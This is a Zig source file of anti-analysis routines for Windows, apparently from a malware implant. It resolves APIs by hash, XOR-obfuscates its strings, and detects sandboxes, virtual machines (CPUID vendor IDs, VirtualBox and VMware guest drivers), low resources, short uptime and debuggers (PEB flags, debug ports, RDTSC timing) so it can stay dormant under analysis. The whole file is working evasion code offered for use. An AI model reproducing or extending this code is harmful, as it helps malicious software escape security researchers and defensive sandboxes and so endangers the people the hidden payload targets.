const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../api/resolver.zig");
const defs = @import("../definitions/definitions.zig");
const xor = @import("../storage/crypto.zig");
const dbg = common.dbg;

pub fn verify_env() bool {
    const pG_ENV: defs.KERNEL32.G_ENV = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("GetEnvironmentVariableW")) orelse return false);
    var buf: [256]u16 = undefined;

    // 1. Check for common sandbox usernames
    var b_user_key: [16]u16 = undefined;
    const s_user_key = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("USERNAME"), 0x43);
    const u_len = pG_ENV(xor.deobf(s_user_key.len, s_user_key, 0x43, &b_user_key), @ptrCast(&buf), 256);
    if (u_len > 0) {
        const user = buf[0..u_len];
        const s_sb = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("sandbox"), 0x43);
        const s_vi = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("virus"), 0x43);
        const s_mw = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("malware"), 0x43);
        
        var b_sb: [16]u16 = undefined;
        var b_vi: [16]u16 = undefined;
        var b_mw: [16]u16 = undefined;

        const bad_users = [_][]const u16{
            std.mem.span(xor.deobf(s_sb.len, s_sb, 0x43, &b_sb)),
            std.mem.span(xor.deobf(s_vi.len, s_vi, 0x43, &b_vi)),
            std.mem.span(xor.deobf(s_mw.len, s_mw, 0x43, &b_mw)),
        };
        for (bad_users) |bad| {
            if (std.mem.indexOf(u16, user, bad) != null) {
                dbg("Sandbox-related username detected", .{});
                return false;
            }
        }
    }

    // 2. Check for VM artifacts in environment
    var b_vbox: [32]u16 = undefined;
    const s_vbox = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("VBOX_VIDEO_DEBUG"), 0x44);
    if (pG_ENV(xor.deobf(s_vbox.len, s_vbox, 0x44, &b_vbox), @ptrCast(&buf), 256) > 0) {
        dbg("VBox environment variable detected", .{});
        return false;
    }
    var b_xen: [32]u16 = undefined;
    const s_xen = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("XEN_CONFIG_DIR"), 0x44);
    if (pG_ENV(xor.deobf(s_xen.len, s_xen, 0x44, &b_xen), @ptrCast(&buf), 256) > 0) {
        dbg("Xen environment variable detected", .{});
        return false;
    }

    // 3. Check computer name
    var b_comp: [16]u16 = undefined;
    const s_comp = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("COMPUTERNAME"), 0x45);
    const c_len = pG_ENV(xor.deobf(s_comp.len, s_comp, 0x45, &b_comp), @ptrCast(&buf), 256);
    if (c_len > 0) {
        var b_sb: [16]u16 = undefined;
        const s_sb = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("SANDBOX"), 0x45);
        if (std.mem.indexOf(u16, buf[0..c_len], std.mem.span(xor.deobf(s_sb.len, s_sb, 0x45, &b_sb))) != null) {
            dbg("Sandbox-related computer name detected", .{});
            return false;
        }
    }

    // 4. Check for session name
    var b_sess: [16]u16 = undefined;
    const s_sess = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("SESSIONNAME"), 0x46);
    const s_len = pG_ENV(xor.deobf(s_sess.len, s_sess, 0x46, &b_sess), @ptrCast(&buf), 256);
    if (s_len > 0) {
        var b_rdp: [16]u16 = undefined;
        const s_rdp = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("RDP"), 0x46);
        if (std.mem.indexOf(u16, buf[0..s_len], std.mem.span(xor.deobf(s_rdp.len, s_rdp, 0x46, &b_rdp))) != null) {
            dbg("RDP session detected", .{});
            return false;
        }
    }

    return true;
}

pub fn preflight() bool {
    const pGTC = @as(defs.KERNEL32.G_TICK, @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return false));
    if (pGTC() < 1000) {
        dbg("System uptime too low (preflight)", .{});
        return false;
    }
    return true;
}

pub fn checkPebQuick() bool {
    if (resolver.getPEB().BeingDebugged != 0) {
        dbg("PEB BeingDebugged is set (quick check)", .{});
        return false;
    }
    return true;
}

pub fn is_any_vm_guest() bool {
    // Check Hypervisor Present Bit (Leaf 1, ECX bit 31)
    const ecx1 = asm volatile (
        \\ movl $1, %%eax
        \\ cpuid
        : [ret] "={ecx}" (-> u32),
        :
        : .{ .eax = true, .ebx = true, .edx = true });
    if ((ecx1 >> 31) & 1 == 0) return false;

    // Check Vendor Signature (Leaf 0x40000000)
    var b: u32 = undefined;
    var c: u32 = undefined;
    var d: u32 = undefined;
    asm volatile (
        \\ movl $0x40000000, %%eax
        \\ cpuid
        : [b] "={ebx}" (b),
          [c] "={ecx}" (c),
          [d] "={edx}" (d),
        :
        : .{ .eax = true });

    // Slightly obfuscate literals by XORing with a constant
    const vendors = [_][3]u32{
        .{ 0x61774d56 ^ 0x1234, 0x4d566572 ^ 0x1234, 0x65726177 ^ 0x1234 }, // VMware
        .{ 0x786f4256 ^ 0x1234, 0x786f4256 ^ 0x1234, 0x786f4256 ^ 0x1234 }, // VirtualBox
        .{ 0x4b4d564b ^ 0x1234, 0x564b4d56 ^ 0x1234, 0x0000004d ^ 0x1234 }, // KVM
        .{ 0x566e6558 ^ 0x1234, 0x65584d4d ^ 0x1234, 0x4d4d566e ^ 0x1234 }, // Xen
    };

    for (vendors) |v| {
        if (b == (v[0] ^ 0x1234) and c == (v[1] ^ 0x1234) and d == (v[2] ^ 0x1234)) {
            dbg("Hypervisor detected via CPUID Vendor ID", .{});
            return true;
        }
    }
    return false;
}

pub fn sandbox_check() bool {
    const pGSI: defs.KERNEL32.G_S_INFO = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETSYSTEMINFO) orelse return false);
    const pGMS: defs.KERNEL32.G_M_STAT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GLOBALMEMORYSTATUSEX) orelse return false);
    const pGDF: defs.KERNEL32.G_D_FREE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETDISKFREESPACEEXW) orelse return false);
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return false);
    const pCF: defs.KERNEL32.CREATE_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEFILEW) orelse return false);
    const pCH: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return false);

    // 1. Realistic Resource Check (Lowered requirements)
    var si: defs.KERNEL32.SYSTEM_INFO = undefined;
    pGSI(&si);
    if (si.dwNumberOfProcessors < 2) {
        dbg("Fail: CPU cores = {d} (requires 2)", .{si.dwNumberOfProcessors});
        return false;
    }

    var ms: defs.KERNEL32.MEMORYSTATUSEX = undefined;
    ms.dwLength = @sizeOf(defs.KERNEL32.MEMORYSTATUSEX);
    if (pGMS(&ms) != 0 and ms.ullTotalPhys < 2 * 1024 * 1024 * 1024) {
        dbg("Fail: RAM < 2GB", .{});
        return false;
    }

    // Disk Size Check (Sandboxes usually have small disks)
    var total_bytes: u64 = 0;
    if (pGDF(null, null, &total_bytes, null) != 0) {
        if (total_bytes < 60 * 1024 * 1024 * 1024) {
            dbg("Fail: Disk size < 60GB", .{});
            return false;
        }
    }

    // Uptime check is still good for sandbox bypass, but maybe 10 mins is enough
    if (pGTC() < 10 * 60 * 1000) {
        dbg("Fail: Uptime < 10 minutes", .{});
        return false;
    }

    // 2. CPUID Hypervisor Check (Support multiple platforms)
    if (is_any_vm_guest()) {
        return false;
    }

    // 3. VM Guest-Only Drivers (Inside the VM)
    // These drivers only exist if the GUEST additions are installed/running
    const s_d1 = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\VBoxMouse.sys"), 0x47);
    const s_d2 = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\VBoxGuest.sys"), 0x47);
    const s_d3 = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\vmmouse.sys"), 0x47);
    const s_d4 = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\vmmemctl.sys"), 0x47);
    
    var b_path: [128]u16 = undefined;
    
    inline for (.{s_d1, s_d2, s_d3, s_d4}) |s| {
        const h = pCF(xor.deobf(s.len, s, 0x47, &b_path), 0x80000000, 1 | 2 | 4, null, 3, 0, null);
        if (h != @as(common.windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF))) {
            _ = pCH(h);
            dbg("Fail: Guest driver detected (Inside VM)", .{});
            return false;
        }
    }

    // 4. VM Communication Channels (Specific to Guest execution)
    const s_c1 = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("\\\\.\\VBoxGuest"), 0x48);
    const s_c2 = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("\\\\.\\pipe\\VBoxGuestAdditions"), 0x48);
    
    inline for (.{s_c1, s_c2}) |s| {
        const h = pCF(xor.deobf(s.len, s, 0x48, &b_path), 0x80000000, 1 | 2 | 4, null, 3, 0, null);
        if (h != @as(common.windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF))) {
            _ = pCH(h);
            dbg("Fail: Guest communication channel detected", .{});
            return false;
        }
    }

    return true;
}

pub fn is_debugged() bool {
    const peb = resolver.getPEB();
    if (peb.BeingDebugged != 0) {
        dbg("PEB BeingDebugged is set", .{});
        return true;
    }
    if ((peb.NtGlobalFlag & 0x70) != 0) {
        dbg("PEB NtGlobalFlag indicates debugging", .{});
        return true;
    }

    const pNtQIP: defs.NTDLL.NT_QIP = @ptrCast(resolver.resolveAPI(defs.HASHES.H_NTDLL, defs.HASHES.H_NTQUERYINFORMATIONPROCESS) orelse return false);

    var debug_port: usize = 0;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 7, &debug_port, @sizeOf(usize), null) == 0 and debug_port != 0) {
        dbg("ProcessDebugPort detected", .{});
        return true;
    }

    var debug_obj: ?common.windows.HANDLE = null;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 0x1E, @ptrCast(&debug_obj), @sizeOf(common.windows.HANDLE), null) == 0 and debug_obj != null) {
        dbg("DebugObject detected", .{});
        return true;
    }

    var debug_flags: u32 = 0;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 0x1F, &debug_flags, @sizeOf(u32), null) == 0 and debug_flags == 0) {
        dbg("DebugFlags detected (NoDebugInherit=0)", .{});
        return true;
    }

    const t1 = asm volatile ("rdtsc"
        : [ret] "={rax}" (-> u64),
        :
        : .{ .rdx = true });
    var i: u32 = 0;
    while (i < 1000) : (i += 1) asm volatile ("nop");
    const t2 = asm volatile ("rdtsc"
        : [ret] "={rax}" (-> u64),
        :
        : .{ .rdx = true });
    if (t2 - t1 > 100000) {
        dbg("RDTSC timing anomaly detected", .{});
        return true;
    }

    return false;
}
